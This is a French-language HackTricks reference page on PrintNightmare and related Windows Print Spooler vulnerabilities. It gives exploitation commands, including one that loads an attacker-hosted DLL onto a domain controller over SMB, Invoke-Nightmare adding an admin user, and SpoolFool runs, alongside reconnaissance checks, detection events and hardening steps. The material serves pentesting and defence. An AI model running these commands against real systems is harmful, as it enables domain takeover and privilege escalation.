# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE du spouleur d’impression Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare est le nom collectif donné à une famille de vulnérabilités du service Windows **Spouleur d’impression** qui permettent **l’exécution de code arbitraire en tant que SYSTEM** et, lorsque le spouleur est accessible via RPC, **l’exécution de code à distance (RCE) sur les contrôleurs de domaine et les serveurs de fichiers**. Les CVE les plus largement exploitées sont **CVE-2021-1675** (initialement classée comme LPE) et **CVE-2021-34527** (RCE complète). Des problèmes ultérieurs tels que **CVE-2021-34481 (« Point & Print »)** et **CVE-2022-21999 (« SpoolFool »)** montrent que la surface d’attaque est encore loin d’être éliminée.

Si vous cherchez à **forcer l’authentification / effectuer un relais** via le spouleur plutôt qu’à obtenir une **RCE/LPE basée sur les pilotes**, consultez [cette autre page sur l’exploitation de la coercition d’imprimante](printers-spooler-service-abuse.md). Cette page porte sur le **chargement de pilotes / DLL en tant que SYSTEM**.

Pour le dépassement de tampon dans le tas distinct lié à **l’énumération des formulaires** et sa limite d’accessibilité en processus, qui exige des droits d’administrateur et `SeDebugPrivilege`, voir [les longueurs de sortie déclarées par l’appelant et les chaînes empaquetées à rebours](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Composants vulnérables et CVE

| Année | CVE | Nom abrégé | Primitive | Remarques |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|« PrintNightmare #1 »|LPE|Corrigée dans la mise à jour cumulative de juin 2021, mais contournée par CVE-2021-34527|
|2021|CVE-2021-34527|« PrintNightmare »|RCE/LPE|`AddPrinterDriverEx` permet aux utilisateurs authentifiés de charger une DLL de pilote depuis un partage distant ; après août 2021, cela nécessite généralement des stratégies Point & Print affaiblies|
|2021|CVE-2021-34481|« Point & Print »|LPE|Installation de pilotes non signés par des utilisateurs non administrateurs|
|2022|CVE-2022-21999|« SpoolFool »|LPE|Création arbitraire de répertoires → dépôt de DLL — fonctionne après les correctifs de 2021|

Tous exploitent l’une des **méthodes RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) ou les relations de confiance au sein de **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Techniques d’exploitation

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Compromission à distance d’un contrôleur de domaine (CVE-2021-34527)

Un utilisateur de domaine authentifié mais **sans privilèges** peut exécuter des DLL arbitraires en tant que **NT AUTHORITY\SYSTEM** sur un spouleur distant (souvent le contrôleur de domaine) en :

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Parmi les PoC populaires figurent **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) et les modules `misc::printnightmare / lsa::addsid` de Benjamin Delpy dans **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Élévation locale de privilèges (toute version de Windows prise en charge, 2021-2024)

La même API peut être appelée **localement** pour charger un pilote depuis `C:\Windows\System32\spool\drivers\x64\3\` et obtenir les privilèges SYSTEM :

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Triage moderne sur les hôtes corrigés

Sur un hôte entièrement à jour, les PoC publics PrintNightmare échouent souvent, car Windows utilise désormais par défaut une installation de pilotes d’imprimante **réservée aux administrateurs** (`RestrictDriverInstallationToAdministrators=1` depuis le 10 août 2021). Avant de lancer un exploit contre une cible, vérifiez d’abord si l’environnement a annulé cette mesure de sécurité pour les déploiements d’imprimantes hérités :<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Les deux valeurs faibles les plus intéressantes sont généralement :<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Sous Linux, vérifiez rapidement que la cible expose les interfaces RPC d’impression concernées avant d’exécuter un PoC :

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Certains outils publics plus récents proposent également une procédure plus sûre de **vérification/liste** avant l’envoi d’une DLL :

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Si vous obtenez `RPC_E_ACCESS_DENIED` (`0x8001011b`) en tant qu’utilisateur à faibles privilèges, il s’agit généralement du comportement par défaut postérieur à 2021, et non d’un échec de transport.

> Sous Windows 11 22H2 et versions ultérieures, ainsi que sur les versions client plus récentes, l’impression à distance utilise par défaut **RPC sur TCP** et **RPC sur des canaux nommés** (`\PIPE\spoolss`) est désactivé, sauf réactivation explicite. Certains PoC plus anciens et certaines notes de laboratoire supposent encore que le canal nommé est accessible.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Abus de Package Point & Print sur les réseaux « corrigés »

De nombreux environnements d’entreprise sont restés **vulnérables en raison de leur politique** après les correctifs initiaux de 2021, car les processus du centre d’assistance ou des serveurs d’impression exigeaient toujours que les utilisateurs non administrateurs installent ou mettent à jour les pilotes. En pratique, le scénario d’attaque devient :

- Si les invites de sécurité sont entièrement désactivées, le **PrintNightmare classique avec DLL arbitraire** reste la méthode la plus directe.
- Si `Only use Package Point and Print` est activé, il faut généralement passer par une méthode utilisant un **pilote signé compatible avec les packages** , plutôt que par le dépôt brut d’une DLL.<sup>[[3]](#references)</sup>
- Des recherches menées en 2024 ont montré que **`Package Point and Print - Approved servers` ne constitue pas à lui seul une frontière de confiance solide** : si un attaquant peut usurper ou détourner la résolution de noms pour l’un des serveurs d’impression approuvés, les victimes peuvent toujours être redirigées vers un serveur malveillant qui satisfait aux vérifications de stratégie.<sup>[[4]](#references)</sup>
- Même la combinaison du renforcement UNC et de la contrainte RPC sur SMB peut s’avérer fragile, car les clients modernes peuvent **basculer vers RPC sur TCP**.<sup>[[4]](#references)</sup>

C’est pourquoi l’exploitation moderne de vulnérabilités de type PrintNightmare consiste souvent davantage à **abuser des stratégies de déploiement d’imprimantes en entreprise** qu’à rejouer à l’identique le PoC original de 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – contournement des correctifs de 2021

Les correctifs de Microsoft de 2021 ont bloqué le chargement de pilotes à distance, mais **n’ont pas renforcé les autorisations sur les répertoires**. SpoolFool exploite le paramètre `SpoolDirectory` pour créer un répertoire arbitraire sous `C:\Windows\System32\spool\drivers\`, y dépose une DLL malveillante et force le spouleur à la charger :<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> L’exploit fonctionne sur les versions de Windows 7 à Windows 11 et de Server 2012R2 à 2022 entièrement corrigées, avant les mises à jour de février 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Détection et recherche de menaces

* **Journaux PrintService** – activez le canal *Microsoft-Windows-PrintService/Operational* et surveillez l’**événement 316** (pilote ajouté ou mis à jour, avec généralement le nom des DLL) lors des tentatives réussies comme échouées. Associez-le aux **événements 808/811** en cas d’échec suspect du chargement d’un module ou d’un pilote du spouleur.
* **Sysmon** – `Event ID 7` (image chargée) ou `11/23` (écriture/suppression de fichier) dans `C:\Windows\System32\spool\drivers\*`, lorsque le processus parent est **spoolsv.exe**.
* **Filiation des processus** – déclenchez une alerte dès que **spoolsv.exe** lance `cmd.exe`, `rundll32.exe`, PowerShell ou tout autre processus enfant non signé inattendu.
* **Télémétrie réseau** – les récupérations SMB inattendues depuis `spoolsv.exe` vers des partages contrôlés par un attaquant, ou un trafic RPC d’impression inhabituel provenant de serveurs qui ne devraient pas faire office de serveurs d’impression, constituent des pistes très révélatrices.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Atténuation et renforcement de la sécurité

1. **Appliquer les correctifs!** – Installez la dernière mise à jour cumulative sur chaque hôte Windows où le service Spouleur d’impression est installé.
2. **Désactivez le spouleur là où il n’est pas nécessaire**, en particulier sur les contrôleurs de domaine :
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Bloquez les connexions à distance** tout en autorisant l’impression locale – stratégie de groupe : `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Réservez Point and Print aux administrateurs** en définissant :
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Consignes détaillées dans l’article KB5005652 de Microsoft<sup>[[1]](#references)</sup>
5. Si les exigences métier imposent `RestrictDriverInstallationToAdministrators=0`, considérez toute autre stratégie d’impression comme une **mesure d’atténuation partielle uniquement**. À tout le moins, privilégiez les **pilotes prenant en charge les packages**, activez **Utiliser uniquement Point and Print avec packages** et limitez **Point and Print avec packages - Serveurs approuvés** aux serveurs d’impression explicitement autorisés dans la forêt.<sup>[[3]](#references)</sup>
6. **Ne rétablissez pas la confidentialité RPC des imprimantes à une valeur moins sécurisée** simplement pour corriger des mappages d’imprimantes défectueux. Les environnements qui définissent `RpcAuthnLevelPrivacyEnabled=0` annulent le renforcement ajouté pour **CVE-2021-1678** et méritent généralement une attention particulière lors d’une intervention.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Recherches et outils connexes

* Modules [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – implémentation standard d’Impacket avec les modes `-check`, `-list` et `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – outil enveloppe avec livraison SMB intégrée, prise en charge de plusieurs cibles et modes `MS-RPRN` et `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – exploitation de pilotes d’imprimante vulnérables fournis par l’utilisateur via Point and Print avec packages
* Exploit et write-up de SpoolFool
* Micropatchs 0patch pour SpoolFool et d’autres bogues du spouleur

Si vous voulez **forcer l’authentification** via le spouleur au lieu de charger un pilote, passez à [l’exploitation du service de spouleur d’impression](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Microsoft – KB5005652 : gérer le nouveau comportement par défaut d’installation des pilotes avec Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool : CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Guide pratique de PrintNightmare en 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare n’est pas encore terminé](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Exploitation de l’ingénierie inverse ER 11 (PDF de recherche complet)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
